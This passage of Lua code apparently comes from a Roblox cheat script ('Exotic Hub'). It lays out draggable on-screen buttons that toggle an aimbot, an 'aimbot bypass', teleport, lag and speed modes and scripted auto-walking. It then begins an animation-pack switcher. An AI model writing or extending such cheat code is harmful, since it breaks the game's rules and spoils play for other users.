				if b and b.Visible then
					local us = b:FindFirstChild("QuickButtonSizeScale")
					if us then us.Scale = sc * 0.92 end
					b.Position = UDim2.fromOffset(math.floor(outX), math.floor(outY + oi * (outSize + outGap)))
					oi = oi + 1
				end
			end
		end
	end
	_G.__ExoticQuickPanelLayout = layoutQuickPanelGrid
	local function updateQuickPanel()
		layoutQuickPanelGrid()
		if _G.__ExoticQuickPanel ~= true then
			if quickPanel.Visible then quickPanel.Visible = false end
			local fullSc = _G.__ExoticButtonsSize or 1
			for _, item in ipairs(quickBgItems) do
				local us = item.button and item.button:FindFirstChild("QuickButtonSizeScale")
				if us and us.Scale ~= fullSc then us.Scale = fullSc end
			end
			return
		end
		local origin = quickButtons.AbsolutePosition
		local insideSet = {}
		if PANEL_ROWS then
			for _, r in ipairs(PANEL_ROWS) do
				for col = 1, 2 do if r[col] then insideSet[r[col]] = true end end
			end
		end
		local minX, minY, maxX, maxY
		for _, item in ipairs(quickBgItems) do
			local b = item.button
			local use = b and b.Parent and b.Visible and (next(insideSet) == nil or insideSet[b])
			if use then
				local pos = b.AbsolutePosition - origin
				local sz = b.AbsoluteSize
				minX = math.min(minX or pos.X, pos.X)
				minY = math.min(minY or pos.Y, pos.Y)
				maxX = math.max(maxX or (pos.X + sz.X), pos.X + sz.X)
				maxY = math.max(maxY or (pos.Y + sz.Y), pos.Y + sz.Y)
				if b.BackgroundTransparency ~= 0.28 then b.BackgroundTransparency = 0.28 end
			end
		end
		if not minX then
			if quickPanel.Visible then quickPanel.Visible = false end
			return
		end
		local pad = _G.__ExoticRealMobile and 12 or 10
		quickPanel.Position = UDim2.fromOffset(math.floor(minX - pad), math.floor(minY - pad))
		quickPanel.Size = UDim2.fromOffset(math.ceil(maxX - minX + pad * 2), math.ceil(maxY - minY + pad * 2))
		quickPanel.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
		quickPanel.BackgroundTransparency = 0
		quickPanel.Image = ""
		quickPanel.ImageTransparency = 1
		quickPanelStroke.Color = quickAccent()
		if not quickPanel.Visible then quickPanel.Visible = true end
	end
	local function quickBgThemeKey()
		if _G.__ExoticHalloweenMode == true or toggleStates["Halloween Mode"] == true then return "halloween" end
		local ct = _G["_ExoticHub_UI_ColorTheme"]
		if ct == "purple" or ct == "green" or ct == "black" or ct == "bw" then return (ct == "bw") and "black" or ct end
		return "azure"
	end
	local function applyQuickBg()
	local host = _G.__ExoticQuickButtonsFrame
	if host then
		for _, d in ipairs(host:GetDescendants()) do
			if d.Name == "QuickBgImage" or d.Name == "SharedImg" then
				pcall(function()
					if d:IsA("ImageLabel") then
						d.Visible = false
						d.Image = ""
						d.ImageTransparency = 1
					end
				end)
			elseif d.Name == "MobileBgClip" or d.Name == "Tint" then
				pcall(function() d:Destroy() end)
			end
		end
	end
end
	_G.__ExoticApplyQuickBg = applyQuickBg
	applyQuickBg()
	pcall(function()
	end)
	quickTapBlocked.custom.getByName = function(name)
	for _, customSpeed in ipairs(customSpeeds) do
	if customSpeed.name == name then return customSpeed end
	end
	return nil
	end
	quickTapBlocked.custom.getSelected = function()
	local selectedCustomSpeed = quickTapBlocked.custom.getByName(selectedMode)
	if selectedCustomSpeed then
	quickTapBlocked.custom.lastName = selectedCustomSpeed.name
	return selectedCustomSpeed
	end
	return quickTapBlocked.custom.getByName(quickTapBlocked.custom.lastName) or customSpeeds[1]
	end
	local function setQuickVisual(button, stroke, active)
	button:SetAttribute("QActive", active == true)
	button.BackgroundTransparency = 0
	button.BackgroundColor3 = quickBase()
	local qGrad = button:FindFirstChild("QuickActiveGradient")
	if qGrad then qGrad.Enabled = false end
	local idle = button:FindFirstChild("QuickIdleBorder")
	if idle then idle.Color = Color3.new(1, 1, 1); idle.Transparency = 0 end
	local shapeOutline = button:FindFirstChild("QuickShapeOutline")
	if shapeOutline then shapeOutline.Transparency = 1 end
	button.TextColor3 = Color3.fromRGB(255, 255, 255)
	button.TextStrokeTransparency = 1
	button.TextStrokeColor3 = Color3.fromRGB(255, 255, 255)
	if active then
		if stroke then
			stroke.Enabled = true
			stroke.Color = Color3.new(1, 1, 1)
			stroke.Thickness = _G.__ExoticRealMobile and 8 or 6
			stroke.Transparency = 0
			stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
		end
	else
		if stroke and not button:GetAttribute("QPressed") then
			stroke.Transparency = 1
		end
	end
	end
	local function toggleQuickFeature(featureName)
	local blockedWhileStealing = {}
	local newState = not (toggleStates[featureName] == true)
	if newState and blockedWhileStealing[featureName] and Player:GetAttribute("Stealing") == true then
	return
	end
	toggleStates[featureName] = newState
	if toggleStateSetters[featureName] then pcall(toggleStateSetters[featureName], newState) end
	if FeaturePostToggle[featureName] then pcall(FeaturePostToggle[featureName], newState) end
	saveConfig()
	end
	local movableButtons = {
	autoLeftButton, autoRightButton, aimbotButton, bypassAimbotButton, tpBatButton, dropButton, tpDownButton,
	speedModeButton, laggerCarryButton, instaResetButton, carrySpeedButton, quickTapBlocked.custom.button,
	}
	task.spawn(function()
	while quickButtons and quickButtons.Parent do
	task.wait(0.4)
	pcall(function()
	local base = quickBase()
	local all = {}
	for _, b in ipairs(movableButtons) do all[#all + 1] = b end
	all[#all + 1] = autoplayButton
	for _, b in ipairs(all) do
	if b and b.Parent and not b:GetAttribute("QPressed") then
	local ib = b:FindFirstChild("QuickIdleBorder")
	b.TextColor3 = Color3.fromRGB(255, 255, 255)
	if ib then ib.Color = Color3.new(1, 1, 1); ib.Transparency = 0 end
	local so = b:FindFirstChild("QuickShapeOutline")
	if so then so.Transparency = 1 end
	if not b:GetAttribute("QPressSaved") then
		b.BackgroundColor3 = base
	end
	local st = b:FindFirstChild("QuickBlueOutline")
	if st then
		if b:GetAttribute("QActive") == true then
			st.Enabled = true
			st.Color = Color3.new(1, 1, 1)
			st.Thickness = _G.__ExoticRealMobile and 6 or 5
			st.Transparency = 0
		elseif not b:GetAttribute("QPressed") then
			st.Transparency = 1
		end
	end
	end
	end
	end)
	end
	end)
	task.defer(function()
	for _, button in ipairs(movableButtons) do
	local saved = quickButtonPositions[button.Name]
	if saved and saved.x and saved.y then
	local x, y = placeInsideViewport(button, 0, saved.x, 0, saved.y, _G.__ExoticButtonsSize or 1)
	button.Position = UDim2.new(0, x, 0, y)
	quickButtonPositions[button.Name] = { x = x, y = y }
	else
	local position = button.Position
	placeInsideViewport(button, position.X.Scale, position.X.Offset, position.Y.Scale, position.Y.Offset, _G.__ExoticButtonsSize or 1)
	end
	end
	end)
	local draggingQuickButton = nil
	local quickDragStart = nil
	local quickDragPosition = nil
	local quickDragInput = nil
	local quickDragMoved = false
	_G.__ExoticSetButtonsSize = function(value)
		local size = tonumber((tostring(value):gsub(",", ".")))
		if not size or size ~= size or math.abs(size) == math.huge then return _G.__ExoticButtonsSize end
		size = math.floor(math.clamp(size, 0.5, 2) * 100 + 0.5) / 100
		_G.__ExoticButtonsSize = size
		draggingQuickButton, quickDragStart, quickDragPosition, quickDragInput = nil, nil, nil, nil
		quickDragMoved = false
		for _, button in ipairs(movableButtons) do
			button.QuickButtonSizeScale.Scale = size
			local position = button.Position
			local x, y = placeInsideViewport(button, position.X.Scale, position.X.Offset, position.Y.Scale, position.Y.Offset, size)
			if quickButtonPositions[button.Name] then quickButtonPositions[button.Name] = {x = x, y = y} end
		end
		saveConfig()
		return size
	end
	local function applyQuickButtonShape(shape)
		shape = "Rectangle"
		if not _G.__ExoticRealMobile and _G.__ExoticButtonsShape == "Circle" then
			shape = "Circle"
		end
		_G.__ExoticButtonsShape = shape
		local r = _G.__ExoticRealMobile and 6 or 5
		for _, button in ipairs(movableButtons) do
			if button and button.Parent then
				local wide = button:GetAttribute("QuickWideRect") == true
				button:SetAttribute("QuickButtonShape", shape)
				local corner = button:FindFirstChild("QuickShapeCorner")
				if not corner then corner = button:FindFirstChildOfClass("UICorner") end
				if not corner then
					corner = Instance.new("UICorner")
					corner.Name = "QuickShapeCorner"
					corner.Parent = button
				end
				if shape == "Circle" and not wide then
					corner.CornerRadius = UDim.new(1, 0)
				else
					corner.CornerRadius = UDim.new(0, wide and 8 or r)
				end
				local bgImg = button:FindFirstChild("QuickBgImage")
				local bgCorner = bgImg and bgImg:FindFirstChildOfClass("UICorner")
				if bgCorner then
					bgCorner.CornerRadius = (shape == "Circle" and not wide) and UDim.new(1, 0) or UDim.new(0, math.max(8, (wide and 14 or r) - 2))
				end
				local oldFrame = button:FindFirstChild("QuickSquareFrame")
				if oldFrame then oldFrame:Destroy() end
			end
		end
		if type(_G.__ExoticApplyQuickBg) == "function" then pcall(_G.__ExoticApplyQuickBg) end
	end
	_G.__ExoticSetButtonsShape = function(shape)
		applyQuickButtonShape(shape)
		saveConfig()
		if toggleVisualUpdaters["ButtonsShapePicker"] then pcall(toggleVisualUpdaters["ButtonsShapePicker"]) end
		return _G.__ExoticButtonsShape
	end
	task.defer(function()
		applyQuickButtonShape(_G.__ExoticButtonsShape or "Rectangle")
	end)
	quickTapBlocked.resetPositions = function()
	if draggingQuickButton then
		local button = draggingQuickButton
		quickTapBlocked[button] = true
		task.delay(0.2, function() quickTapBlocked[button] = nil end)
	end
	draggingQuickButton = nil
	quickDragStart = nil
	quickDragPosition = nil
	quickDragInput = nil
	quickDragMoved = false
	table.clear(quickButtonPositions)
	_G.__ExoticQuickPanelOrigin = nil
	_G.__ExoticQuickPanelDragOrigin = nil
	_G.__ExoticGuiPositionsReset = true
	for _, button in ipairs(movableButtons) do
		if button and button.Parent then
			local position = button:GetAttribute("OriginalPosition")
			if typeof(position) ~= "UDim2" then
				position = button.Position
				button:SetAttribute("OriginalPosition", position)
			end
			button.Position = position
			pcall(function()
				placeInsideViewport(button, position.X.Scale, position.X.Offset, position.Y.Scale, position.Y.Offset, _G.__ExoticButtonsSize or 1)
			end)
			quickButtonPositions[button.Name] = nil
		end
	end
	for name, resetPosition in pairs(_G.__ExoticGuiPositionResetters or {}) do
		pcall(resetPosition)
	end
	_G["_ExoticHub_UI_ModernMiniPos"] = nil
	pcall(saveConfig)
	end
	_G.__ExoticResetButtonPositions = quickTapBlocked.resetPositions
	local function quickButtonsAreLocked()
	return toggleStates["Lock Buttons"] == true
	end
	local function updateQuickButtonPosition(input)
	if not draggingQuickButton or not quickDragStart or not quickDragPosition then return end
	local delta = input.Position - quickDragStart
	if delta.Magnitude > 6 then
	quickDragMoved = true
	end
	if _G.__ExoticQuickPanel == true and typeof(_G.__ExoticQuickPanelDragOrigin) == "Vector2" then
	_G.__ExoticQuickPanelOrigin = _G.__ExoticQuickPanelDragOrigin + Vector2.new(delta.X, delta.Y)
	layoutQuickPanelGrid()
	return
	end
	local viewport = workspace.CurrentCamera and workspace.CurrentCamera.ViewportSize or Vector2.new(0, 0)
	local size = draggingQuickButton.AbsoluteSize
	local x = math.clamp(quickDragPosition.X.Offset + delta.X, 0, math.max(0, viewport.X - size.X))
	local y = math.clamp(quickDragPosition.Y.Offset + delta.Y, 0, math.max(0, viewport.Y - size.Y))
	draggingQuickButton.Position = UDim2.new(0, x, 0, y)
	end
	for _, button in ipairs(movableButtons) do
	button.InputBegan:Connect(function(input)
	if quickButtonsAreLocked() then return end
	if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
	draggingQuickButton = button
	quickDragStart = input.Position
	quickDragPosition = button.Position
	quickDragInput = input
	quickDragMoved = false
	_G.__ExoticQuickPanelDragOrigin = (typeof(_G.__ExoticQuickPanelOrigin) == "Vector2") and _G.__ExoticQuickPanelOrigin or Vector2.new(button.Position.X.Offset, button.Position.Y.Offset)
	end
	end)
	end
	_G.__ExoticTrackConn(UserInputService.InputChanged:Connect((function(input)
	if not draggingQuickButton or quickButtonsAreLocked() then return end
	if input.UserInputType == Enum.UserInputType.MouseMovement or input == quickDragInput then
	updateQuickButtonPosition(input)
	end
	end)))
	_G.__ExoticTrackConn(UserInputService.InputEnded:Connect(function(input)
	local isMouseRelease = quickDragInput and quickDragInput.UserInputType == Enum.UserInputType.MouseButton1 and input.UserInputType == Enum.UserInputType.MouseButton1
	if draggingQuickButton and (input == quickDragInput or isMouseRelease) then
	local movedButton = draggingQuickButton
	draggingQuickButton = nil
	quickDragStart = nil
	quickDragPosition = nil
	quickDragInput = nil
	if quickDragMoved then
	if _G.__ExoticQuickPanel ~= true then
	quickButtonPositions[movedButton.Name] = {
	x = movedButton.Position.X.Offset,
	y = movedButton.Position.Y.Offset,
	}
	end
	saveConfig()
	quickTapBlocked[movedButton] = true
	task.delay(0.2, function()
	quickTapBlocked[movedButton] = nil
	end)
	end
	end
	end))
	local function connectQuickButton(button, callback)
	button.Activated:Connect(function()
	if quickTapBlocked[button] then
	quickTapBlocked[button] = nil
	return
	end
	callback()
	end)
	end
	connectQuickButton(aimbotButton, function() toggleQuickFeature("Aimbot") end)
	connectQuickButton(bypassAimbotButton, function()
		local isBypass = (_G._AdaptBatMode == "BYPASS") and not _G.__ExoticAimbotHP
		if toggleStates["Aimbot"] == true and isBypass then
			toggleQuickFeature("Aimbot")
		else
			if not isBypass and _G.__ExoticSelectAimMode then pcall(_G.__ExoticSelectAimMode, "Bypass") end
			if toggleStates["Aimbot"] ~= true then toggleQuickFeature("Aimbot") end
		end
	end)
	connectQuickButton(tpBatButton, function()
		if FeatureToggles["TP Bat"] then
			pcall(FeatureToggles["TP Bat"])
		else
			toggleQuickFeature("TP Bat")
		end
	end)
	connectQuickButton(tpDownButton, function()
	if FeatureToggles["TP Down"] then pcall(FeatureToggles["TP Down"]) end
	end)
	connectQuickButton(dropButton, function()
	if FeatureToggles["Drop"] then pcall(FeatureToggles["Drop"], "button") end
	end)
	local function toggleCarryQuick()
	if FeatureToggles["Carry Speed"] then
	pcall(FeatureToggles["Carry Speed"])
	else
	toggleQuickFeature("Carry Speed")
	end
		end
	connectQuickButton(carrySpeedButton, toggleCarryQuick)
	connectQuickButton(speedModeButton, function()
	if toggleStates["Carry Speed"] == true then
		toggleCarryQuick()
	end
	if selectedMode == "Lagger" then
		selectMode("Normal")
	else
		selectMode("Lagger")
	end
	end)
	local sideRun = { conn = nil, side = nil, phase = 1 }
	local SIDE_AP = {
		left = {
			p1 = Vector3.new(-476.48, -6.28, 92.73),
			p2 = Vector3.new(-483.12, -4.95, 94.80),
			face = Vector3.new(-482.25, -4.96, 92.09),
		},
		right = {
			p1 = Vector3.new(-476.16, -6.52, 25.62),
			p2 = Vector3.new(-483.06, -5.03, 25.48),
			face = Vector3.new(-482.06, -6.93, 35.47),
		},
	}
	local function stopSideRun()
		local conn = sideRun.conn
		if conn then pcall(function() conn:Disconnect() end) end
		sideRun.conn, sideRun.side, sideRun.phase = nil, nil, 1
		_G.__ExoticSideRun = nil
		_G.__ExoticSideRunActive = false
		if not toggleStates["Autoplay"] then _G.__ExoticForceAutoplaySide = nil end
		local char = Player.Character
		local hum = char and char:FindFirstChildOfClass("Humanoid")
		if hum then pcall(function() hum:Move(Vector3.zero, false) end) end
	end
	local function startSideRun(side)
		stopSideRun()
		local pts = SIDE_AP[side]
		if not pts then return end
		pcall(function() if _G.__stopAutoplay then _G.__stopAutoplay() end end)
		pcall(function() if _G.__deactivateBatExclusive then _G.__deactivateBatExclusive("AutoSide") end end)
		if toggleStates["TP Bat"] and _G.ExoticAutoBat then pcall(function() _G.ExoticAutoBat.SetEnabled(false) end) end
		sideRun.side, sideRun.phase = side, 1
		_G.__ExoticSideRun = side
		_G.__ExoticSideRunActive = true
		_G.__ExoticForceAutoplaySide = side
		pcall(function()
				local c0 = Player.Character
				local r0 = c0 and c0:FindFirstChild("HumanoidRootPart")
				if r0 then r0:SetNetworkOwner(Player) end
			end)
			sideRun.conn = RunService.Heartbeat:Connect(function(dt)
			local char = Player.Character
			local root = char and char:FindFirstChild("HumanoidRootPart")
			local hum = char and char:FindFirstChildOfClass("Humanoid")
			if not root or not hum or hum.Health <= 0 then stopSideRun(); return end
			local state = hum:GetState()
			if hum.PlatformStand or state == Enum.HumanoidStateType.Physics
				or state == Enum.HumanoidStateType.Ragdoll or state == Enum.HumanoidStateType.FallingDown then
				stopSideRun(); return
			end
			local speed = math.max(1, tonumber(speedValues.NormalBoost) or 60)
			local target = (sideRun.phase == 1) and pts.p1 or pts.p2
			local flat = Vector3.new(target.X - root.Position.X, 0, target.Z - root.Position.Z)
			if flat.Magnitude < 1.5 then
				if sideRun.phase == 1 then
					sideRun.phase = 2
					target = pts.p2
					flat = Vector3.new(target.X - root.Position.X, 0, target.Z - root.Position.Z)
				else
					root.AssemblyLinearVelocity = Vector3.new(0, root.AssemblyLinearVelocity.Y, 0)
					root.AssemblyAngularVelocity = Vector3.zero
					local facePos = Vector3.new(pts.face.X, root.Position.Y, pts.face.Z)
					stopSideRun()
					if (facePos - root.Position).Magnitude > 0.01 then
						root.CFrame = CFrame.lookAt(root.Position, facePos)
					end
					return
				end
			end
			if flat.Magnitude < 0.001 then return end
			local move = flat.Unit
			local step = math.max(dt or 1/60, 1/240)
			speed = math.min(speed, flat.Magnitude / step)
			root.AssemblyLinearVelocity = Vector3.new(move.X * speed, root.AssemblyLinearVelocity.Y, move.Z * speed)
		end)
	end
	_G.__ExoticTrackStopper(stopSideRun)
	_G.__ExoticTrackConn(Player.CharacterRemoving:Connect(stopSideRun))
	local function autoplaySideQuick(side)
		if sideRun.side == side then stopSideRun() else startSideRun(side) end
	end
	connectQuickButton(autoLeftButton, function() autoplaySideQuick("left") end)
	connectQuickButton(autoRightButton, function() autoplaySideQuick("right") end)
	connectQuickButton(instaResetButton, function()
	if FeatureToggles["Insta Reset"] then pcall(FeatureToggles["Insta Reset"]) end
	end)
	connectQuickButton(laggerCarryButton, function()
		local isBypass = (_G._AdaptBatMode == "BYPASS") and not _G.__ExoticAimbotHP
		if toggleStates["Aimbot"] == true and isBypass then
			toggleQuickFeature("Aimbot")
		else
			if not isBypass and _G.__ExoticSelectAimMode then pcall(_G.__ExoticSelectAimMode, "Bypass") end
			if toggleStates["Aimbot"] ~= true then toggleQuickFeature("Aimbot") end
		end
	end)
	_G.__ExoticAutoplaySideToggle = autoplaySideQuick
	connectQuickButton(quickTapBlocked.custom.button, function()
	local customSpeed = quickTapBlocked.custom.getSelected()
	if customSpeed and selectedMode ~= customSpeed.name then
	selectMode(customSpeed.name)
	end
	end)
	local quickUpdateAccumulator = 0
	local quickLast = {}
	_G.__ExoticRefreshQuickButtonTheme = function()
		quickLast = {}
	end
	_G.__ExoticTrackConn(RunService.Heartbeat:Connect((function(dt)
	quickUpdateAccumulator = quickUpdateAccumulator + (dt or 0)
	if quickUpdateAccumulator < 0.1 then return end
	quickUpdateAccumulator = 0
	local showButtons = toggleStates["Show Buttons"] == true
	if quickLast.show ~= showButtons then quickButtons.Visible = showButtons; quickLast.show = showButtons end
	do
		local bgKey = quickBgThemeKey() .. ":" .. tostring(_G.__ExoticQuickBgIndex) .. ":" .. tostring(_G.__ExoticButtonsShape) .. ":" .. tostring(_G.__ExoticQuickPanel)
			.. ":" .. tostring(_G["_ExoticHub_UI_BgIndex"]) .. ":" .. tostring(_G["_ExoticHub_UI_HalloweenBgIndex"])
			.. ":" .. tostring(_G["_ExoticHub_UI_ColorTheme"]) .. ":" .. tostring(_G.__ExoticHalloweenMode)
		do
			local okA, accNow = pcall(quickAccent)
			local ak = okA and tostring(accNow) or "x"
			if quickLast.accentKey ~= ak then quickLast = {}; quickLast.accentKey = ak end
		end
		if bgKey ~= quickBgKeyLast then applyQuickBg() end
		updateQuickPanel()
	end
	if not showButtons then return end
	do
		local hidden = type(_G.__ExoticHiddenQuickButtons) == "table" and _G.__ExoticHiddenQuickButtons or {}
		local map = {
			["AUTO LEFT"] = autoLeftButton,
			["AUTO RIGHT"] = autoRightButton,
			["TP BAT"] = tpBatButton,
			["BAT AIMBOT"] = aimbotButton,
			["DROP"] = dropButton,
			["TP DOWN"] = tpDownButton,
			["LAGGER MODE"] = speedModeButton,
			["BAT BYPASS"] = laggerCarryButton,
			["INSTA RESET"] = instaResetButton,
			["CARRY MODE"] = carrySpeedButton,
			["AUTO PLAY"] = autoplayButton,
			["CUSTOM SPEED"] = quickTapBlocked.custom.button,
		}
		for label, btn in pairs(map) do
			if btn and btn.Parent then
				local want = hidden[label] ~= true
				if label == "AUTO PLAY" or label == "CUSTOM SPEED" then want = false end
				if btn.Visible ~= want then btn.Visible = want end
			end
		end
	end
	local aimbotActive = toggleStates["Aimbot"] == true
	local carryActive = toggleStates["Carry Speed"] == true
	local autoplayIsActive = toggleStates["Autoplay"] == true
	local activeCustomSpeed = quickTapBlocked.custom.getByName(selectedMode)
	local quickCustomSpeed = activeCustomSpeed or quickTapBlocked.custom.getSelected()
	if quickLast.carryVisible ~= true then carrySpeedButton.Visible = true; quickLast.carryVisible = true end
	local bypassForced = aimbotActive and _G._AdaptBatMode == "BYPASS" and not _G.__ExoticAimbotHP
	local normalAimbotShown = aimbotActive
	if quickLast.aimbot ~= normalAimbotShown then setQuickVisual(aimbotButton, aimbotStroke, normalAimbotShown); quickLast.aimbot = normalAimbotShown end
	if quickLast.bypassAimbot ~= bypassForced then setQuickVisual(bypassAimbotButton, bypassAimbotStroke, bypassForced); quickLast.bypassAimbot = bypassForced end
	local tpBatActive = toggleStates["TP Bat"] == true
	if quickLast.tpBat ~= tpBatActive then setQuickVisual(tpBatButton, tpBatStroke, tpBatActive); quickLast.tpBat = tpBatActive end
	if quickLast.carry ~= carryActive then setQuickVisual(carrySpeedButton, carrySpeedStroke, carryActive); quickLast.carry = carryActive end
	if quickLast.autoplay ~= autoplayIsActive then setQuickVisual(autoplayButton, autoplayStroke, autoplayIsActive); quickLast.autoplay = autoplayIsActive end
	local forcedSide = _G.__ExoticSideRun
	local leftActive, rightActive = forcedSide == "left", forcedSide == "right"
	if quickLast.autoLeft ~= leftActive then setQuickVisual(autoLeftButton, autoLeftStroke, leftActive); quickLast.autoLeft = leftActive end
	if quickLast.autoRight ~= rightActive then setQuickVisual(autoRightButton, autoRightStroke, rightActive); quickLast.autoRight = rightActive end
	local batBypassActive = bypassForced
	if quickLast.batBypass ~= batBypassActive then setQuickVisual(laggerCarryButton, laggerCarryStroke, batBypassActive); quickLast.batBypass = batBypassActive end
	local customSpeedName = quickCustomSpeed and quickCustomSpeed.name or nil
	if quickLast.customName ~= customSpeedName or quickLast.customActive ~= (activeCustomSpeed ~= nil) then
	quickTapBlocked.custom.button.Text = customSpeedName and ("CUSTOM\n" .. string.upper(customSpeedName)) or "NO CUSTOM"
	setQuickVisual(quickTapBlocked.custom.button, quickTapBlocked.custom.stroke, activeCustomSpeed ~= nil)
	quickLast.customName = customSpeedName
	quickLast.customActive = activeCustomSpeed ~= nil
	end
	local isLaggerSpeed = selectedMode == "Lagger"
	if quickLast.lagger ~= isLaggerSpeed then
	speedModeButton.Text = _G.__ExoticRealMobile and (isLaggerSpeed and "NORMAL MODE" or "LAGGER SPEED") or (isLaggerSpeed and "NORMAL MODE" or "LAGGER MODE")
	setQuickVisual(speedModeButton, speedModeStroke, isLaggerSpeed)
	quickLast.lagger = isLaggerSpeed
	end
	if quickLast.actionsInitialized ~= true then
	setQuickVisual(tpDownButton, tpDownStroke, false)
	setQuickVisual(dropButton, dropStroke, false)
	setQuickVisual(instaResetButton, instaResetStroke, false)
	quickLast.actionsInitialized = true
	end
	end)))
	end)()
	do
	local panelsSection = makeUraniumSection(tabPages.Visuals, "PANELS")
	local panelsPanel = Instance.new("Frame", panelsSection)
	panelsPanel.Size = UDim2.new(1, -10, 0, 58)
	panelsPanel.Position = UDim2.new(0, 5, 0, 28)
	panelsPanel.BackgroundColor3 = Color3.fromRGB(20, 22, 31)
	panelsPanel.BackgroundTransparency = 0.12
	panelsPanel.BorderSizePixel = 0
	Instance.new("UICorner", panelsPanel).CornerRadius = UDim.new(0, 8)
	local panelsPanelStroke = Instance.new("UIStroke", panelsPanel)
	panelsPanelStroke.Color = Color3.fromRGB(0, 0, 0)
	panelsPanelStroke.Thickness = 1.2
	panelsPanelStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
	panelsPanelStroke.Transparency = 0.15
	(function()
	local ANIM_PACKS = {
		["Zombie"] = { idle1="rbxassetid://616158929", idle2="rbxassetid://616160636", walk="rbxassetid://616168032", run="rbxassetid://616163682", jump="rbxassetid://616161997", fall="rbxassetid://616157476", climb="rbxassetid://616156119", swim="rbxassetid://616165109", swimidle="rbxassetid://616166655" },
		["Ninja"] = { idle1="rbxassetid://656117400", idle2="rbxassetid://656117400", walk="rbxassetid://656121766", run="rbxassetid://656118852", jump="rbxassetid://656117878", fall="rbxassetid://656115606", climb="rbxassetid://656114359", swim="rbxassetid://656117400", swimidle="rbxassetid://656117400" },
		["Knight"] = { idle1="rbxassetid://657595757", idle2="rbxassetid://657595757", walk="rbxassetid://657552124", run="rbxassetid://657564596", jump="rbxassetid://658409194", fall="rbxassetid://657600338", climb="rbxassetid://658360781", swim="rbxassetid://657595757", swimidle="rbxassetid://657595757" },
		["Elder"] = { idle1="rbxassetid://845397899", idle2="rbxassetid://845397899", walk="rbxassetid://845403856", run="rbxassetid://845386501", jump="rbxassetid://845398858", fall="rbxassetid://845397673", climb="rbxassetid://845392038", swim="rbxassetid://845397899", swimidle="rbxassetid://845397899" },
		["Levitate"] = { idle1="rbxassetid://616006778", idle2="rbxassetid://616006778", walk="rbxassetid://616013216", run="rbxassetid://616013216", jump="rbxassetid://616008936", fall="rbxassetid://616005863", climb="rbxassetid://616003713", swim="rbxassetid://616006778", swimidle="rbxassetid://616006778" },
		["Astronaut"] = { idle1="rbxassetid://891621366", idle2="rbxassetid://891621366", walk="rbxassetid://891636393", run="rbxassetid://891636393", jump="rbxassetid://891627522", fall="rbxassetid://891617961", climb="rbxassetid://891609353", swim="rbxassetid://891621366", swimidle="rbxassetid://891621366" },
		["Pirate"] = { idle1="rbxassetid://750781874", idle2="rbxassetid://750781874", walk="rbxassetid://750785693", run="rbxassetid://750783738", jump="rbxassetid://750782230", fall="rbxassetid://750780242", climb="rbxassetid://750779899", swim="rbxassetid://750781874", swimidle="rbxassetid://750781874" },
		["Toy"] = { idle1="rbxassetid://782841498", idle2="rbxassetid://782841498", walk="rbxassetid://782843345", run="rbxassetid://782842708", jump="rbxassetid://782847020", fall="rbxassetid://782846423", climb="rbxassetid://782843869", swim="rbxassetid://782841498", swimidle="rbxassetid://782841498" },
		["Vampire"] = { idle1="rbxassetid://1083445855", idle2="rbxassetid://1083445855", walk="rbxassetid://1083473930", run="rbxassetid://1083462077", jump="rbxassetid://1083455352", fall="rbxassetid://1083443587", climb="rbxassetid://1083439238", swim="rbxassetid://1083445855", swimidle="rbxassetid://1083445855" },
		["Werewolf"] = { idle1="rbxassetid://1083195517", idle2="rbxassetid://1083195517", walk="rbxassetid://1083178339", run="rbxassetid://1083216690", jump="rbxassetid://1083218792", fall="rbxassetid://1083189019", climb="rbxassetid://1083182000", swim="rbxassetid://1083195517", swimidle="rbxassetid://1083195517" },
		["Rthro"] = { idle1="rbxassetid://2510196951", idle2="rbxassetid://2510196951", walk="rbxassetid://2510202577", run="rbxassetid://2510198475", jump="rbxassetid://2510197830", fall="rbxassetid://2510195892", climb="rbxassetid://2510192778", swim="rbxassetid://2510196951", swimidle="rbxassetid://2510196951" },
		["Stylish"] = { idle1="rbxassetid://616136790", idle2="rbxassetid://616136790", walk="rbxassetid://616146177", run="rbxassetid://616140816", jump="rbxassetid://616139451", fall="rbxassetid://616134815", climb="rbxassetid://616133594", swim="rbxassetid://616136790", swimidle="rbxassetid://616136790" },
	}
	local ANIM_PACK_ORDER = {
		"Off", "Zombie", "Ninja", "Knight", "Elder", "Levitate", "Astronaut",
		"Pirate", "Toy", "Vampire", "Werewolf", "Rthro", "Stylish",
	}
	local currentAnimPack = "Off"
	do
		local saved = tostring(_G.__ExoticAnimationPreset or _G.__ExoticAnimationPackPreset or "")
		if ANIM_PACKS[saved] then
			currentAnimPack = saved
		elseif saved == "Off" or saved == "NONE" or saved == "none" or saved == "" then
			currentAnimPack = "Off"
		end
	end
	_G.__ExoticAnimationPackPreset = currentAnimPack
	_G.__ExoticAnimationPackIndex = 1
	for i, name in ipairs(ANIM_PACK_ORDER) do
		if name == currentAnimPack then
			_G.__ExoticAnimationPackIndex = i
			break
		end
	end
	local originalTryardAnims = nil
	local tryardHeartbeatConn = nil
	local animSelectorLabel = nil
	local setAnimPackVisual = nil
	local function isPackAnim(id)
		if not id then return false end
		for _, pack in pairs(ANIM_PACKS) do
			for _, v in pairs(pack) do
				if v == id then return true end
			end
		end
		return false
	end
	local function saveOriginalAnims(char)
		if not char then return end
		local animate = char:FindFirstChild("Animate")
		if not animate then return end
		local function g(obj) return obj and obj.AnimationId or nil end
		local ids = {
			idle1 = g(animate.idle and animate.idle.Animation1),
			idle2 = g(animate.idle and animate.idle.Animation2),
			walk  = g(animate.walk and animate.walk.WalkAnim),
			run   = g(animate.run  and animate.run.RunAnim),
			jump  = g(animate.jump and animate.jump.JumpAnim),
			fall  = g(animate.fall and animate.fall.FallAnim),
			climb = g(animate.climb and animate.climb.ClimbAnim),
			swim  = g(animate.swim and animate.swim.Swim),
			swimidle = g(animate.swimidle and animate.swimidle.SwimIdle),
		}
		if not isPackAnim(ids.walk) and not isPackAnim(ids.idle1) and not isPackAnim(ids.run) then
			originalTryardAnims = ids
		end
	end
	local function writePackIds(animate, pack)
		if not animate or not pack then return end
		local function s(obj, id)
			if obj and id then pcall(function() obj.AnimationId = id end) end
		end
		s(animate:FindFirstChild("idle") and animate.idle:FindFirstChild("Animation1"), pack.idle1)
		s(animate:FindFirstChild("idle") and animate.idle:FindFirstChild("Animation2"), pack.idle2)
		s(animate:FindFirstChild("walk") and animate.walk:FindFirstChild("WalkAnim"), pack.walk)
